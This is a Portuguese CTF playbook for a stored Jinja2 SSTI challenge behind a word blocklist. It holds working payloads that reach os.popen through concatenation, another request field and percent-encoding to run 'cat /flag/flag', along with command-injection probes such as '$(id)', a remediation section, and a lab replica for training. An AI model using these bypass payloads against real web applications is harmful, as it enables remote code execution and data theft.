# mt4 — Dinastia OpsMonitor: SSTI Jinja2 guardado (notice board) atrás de uma blocklist

> Playbook reconstruído a partir do write-up de um colega (confirmou `{{7*7}}` → 49 e ficou preso
> nos "(render failed)"). Réplica para treinar com blocklist + validação antes da descodificação:
> [../lab/mt4_noticeboard.py](../lab/mt4_noticeboard.py). A blocklist real é desconhecida — o
> **método** abaixo descobre-a.

| | |
|---|---|
| Tipo | inj / web |
| Alvo | `http://mt4.chal.deti:8079` |
| CWEs dados | CWE-179 (validação cedo demais), CWE-184 (lista de proibidos incompleta), CWE-1336 (SSTI); o segundo write-up regista também **CWE-78** |
| Dificuldade | medium-hard (0 solves) |
| Flag | não obtida pelo colega |

## TL;DR (para o exame)

Cada nota do "Notice board" é renderizada como template Jinja2 (Flask). Há uma blocklist de
palavras. 1) descobrir **o que** está bloqueado (palavras em texto simples), 2) construir a cadeia
`lipsum.__globals__.os.popen(...).read()` um passo de cada vez para ver **onde** parte, 3) refazer a
peça bloqueada (`|attr('po'~'pen')`, `request.form.c`, codificação `%70%6fpen` se a app descodifica
depois de validar). Flag provável em `/flag/flag` (ver também `os.listdir('/')`, `os.environ`).

## Como reconhecer

- "Post to the board" + a nota aparece renderizada para todos = **SSTI guardado** (stored).
- CWE-1336 = SSTI. CWE-184 = há uma **blocklist** e tem buracos. CWE-179 = a validação corre
  **antes** de o input ser transformado (descodificado/normalizado) → envia a palavra codificada.
- Uma nota de alguém mostrava `<module 'os' (frozen)>` (escapado em HTML): prova que
  `…__globals__.os` passa no filtro, que é Flask com autoescape e Python ≥ 3.11.

## Como confirmar (é vulnerável?)

| Envia (como nota) | Vês | Conclusão |
|---|---|---|
| `hello` | `hello` | baseline |
| `{{7*7}}` | `49` | template avaliado |
| `{{7*'7'}}` | `7777777` | **Jinja2** (Twig dava 49) |
| `{{config}}` | `<Config {…}>` ou "(render failed)" | Flask (`config`, `request` existem) — ou `config` está bloqueado |
| `{{1/0}}` | "(render failed)" | é assim que um **erro** aparece |
| `abc popen xyz` (sem chavetas!) | "(render failed)" / desaparece | texto simples nunca falha em Jinja → é o **filtro** que bloqueia `popen` |
| `abc lipsum xyz` | `abc lipsum xyz` | `lipsum` não está bloqueado |

Isto é o que faltou ao colega: distinguir **"o filtro apanhou"** de **"o payload está errado"**.

## Passo a passo

1. **O que está bloqueado** (manda cada palavra como texto simples e vê qual some):
   ```bash
   export T=http://mt4.chal.deti:8079
   python scripts/injection/ssti_filter_probe.py "$T/<rota do POST>" --data "message=FUZZ" --view "$T/<página do board>"
   ```
   (rota e nome do campo: F12 → Network ao clicar "Post". Se houver CSRF token, copia-o para `--data`
   e o cookie para `-c`.)
2. **Onde parte a cadeia**:
   ```bash
   python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ" --view "$T/" --chain
   ```
   Ex.: `{{lipsum.__globals__.os}}` OK, `{{lipsum.__globals__.os.popen}}` FAIL → `popen` bloqueado.
3. **Refazer a peça bloqueada** (tabela completa em [ssti.md §4](../../../05-injection/ssti.md)):
   | Bloqueado | Usa |
   |---|---|
   | `popen` / `read` | `\|attr('po'~'pen')`, `\|attr('re'~'ad')` |
   | `flag`, `cat`, `/flag` | o comando noutro campo do POST: `popen(request.form.c)` com `&c=cat /flag/flag` |
   | `_` | `request.form.x` com `&x=__globals__` → `lipsum\|attr(request.form.x)` |
   | tudo isso e a app descodifica depois (CWE-179) | `%70%6fpen`, `%72ead`, `&#112;open`, `ｐｏｐｅｎ` |
   | `popen`/`os` sem volta | ler sem shell: `os.read(os.open('/flag/flag',0),200)`, `__builtins__.open` |
4. **Onde está a flag**: `{{lipsum.__globals__.os.listdir('/')}}`, `…listdir('/flag')`,
   `{{lipsum.__globals__.os.environ}}` (flag em variável de ambiente?).
5. **Ler**: um dos payloads finais abaixo. Se a saída com `flag{` for escondida:
   `|replace('fl'~'ag','FL4G')` ou base64.

## Payload / exploit final (escolher o que passa no filtro)

```bash
# palavras bloqueadas refeitas por concatenação + comando noutro campo (passa "popen", "read", "flag", "cat")
curl -s "$T/post" --data-urlencode "message={{ (lipsum.__globals__.os|attr('po'~'pen'))(request.form.c)|attr('re'~'ad')() }}" \
     --data-urlencode "c=cat /flag/flag"
# CWE-179: a app descodifica DEPOIS de validar → %-encoding (o --data-urlencode codifica o %, e a app desfaz)
curl -s "$T/post" --data-urlencode "message={{ lipsum.__globals__.os.%70%6fpen(request.form.c).%72ead() }}" --data-urlencode "c=cat /flag/flag"
# sem popen: abrir o ficheiro
curl -s "$T/post" --data-urlencode "message={{ (lipsum.__globals__|attr('__get'~'item__')('__bui'~'ltins__'))['op'~'en'](request.form.f)|list }}" --data-urlencode "f=/flag/flag"
curl -s "$T/" | grep -o 'flag{[^}]*}'
```
Todos testados em Flask + Jinja2 3.1 com a blocklist da réplica.

## Porque funciona

A app faz `render_template_string(mensagem)`: o texto do utilizador **é** o template. A proteção é
uma lista de palavras proibidas verificada no texto em bruto; o Jinja2 consegue construir a mesma
palavra de outras formas (concatenação, filtros, outros campos do pedido), e se a app ainda
descodifica o texto depois da verificação, a palavra codificada passa e é descodificada já
"aprovada".

## Correção

Nunca renderizar input como template: `render_template('note.html', body=mensagem)`. Se for
preciso templates do utilizador: `SandboxedEnvironment`, allowlist e validar **depois** de
normalizar/descodificar (canonicalizar primeiro, validar depois).

## Becos sem saída / notas

- "(render failed)" não diz se foi o filtro ou um erro: testar as palavras **sem** `{{ }}`.
- `config`, `request`, `url_for` só existem em Flask; em `jinja2.Template` puro usar `lipsum`,
  `cycler`, `joiner`, `namespace`.
- `'\x5f'` também pode estar na blocklist (`\x`); nesse caso `request.form.x` ou `'%c'|format(95)`.
- O board é partilhado: põe um marcador único na nota (`Z1234Q…Q1234Z`, o script faz isto) para a
  encontrar entre as dos outros.

## Segundo write-up (outro colega, também sem flag)

Log cru: [evidence/logs/mt4-opsmonitor.md](../evidence/logs/mt4-opsmonitor.md). Acrescenta:

- Descrição do chall: *"server-health console: an overview of the monitored hosts across the
  group's six sites, a **state check for each row**, and the night desk's **notice board**"*.
- CWEs registados por ele: **CWE-78**, 179, 184, 1336. O 78 sugere que o fim da cadeia é correr
  comandos: via SSTI (`os.popen`) **ou** pelo "state check" de cada linha (provavelmente um
  `ping`/`curl` ao host) — testar esse campo também:
  `127.0.0.1;sleep 5`, `127.0.0.1%0aid`, `$(id)` (ver [paths/cmdi](../../../paths/cmdi.md)).
- Ele mandou `; sleep 5` e `; echo "here" ; ls -la` para o notice board: a nota apareceu **tal e
  qual**, sem atraso → o notice board não é um sink de shell. Não experimentou `{{7*7}}` (que o
  primeiro colega confirmou → 49). Lição: num campo que reflete texto, testar **template** antes de
  shell.

## Notas relacionadas

- [ssti](../../../05-injection/ssti.md) (§3 filtro vs erro, §4 bypass) · [cmdi-filter-bypass](../../../05-injection/cmdi-filter-bypass.md) (mesma lógica de blocklists)
- [tools/sstimap](../../../tools/sstimap.md)
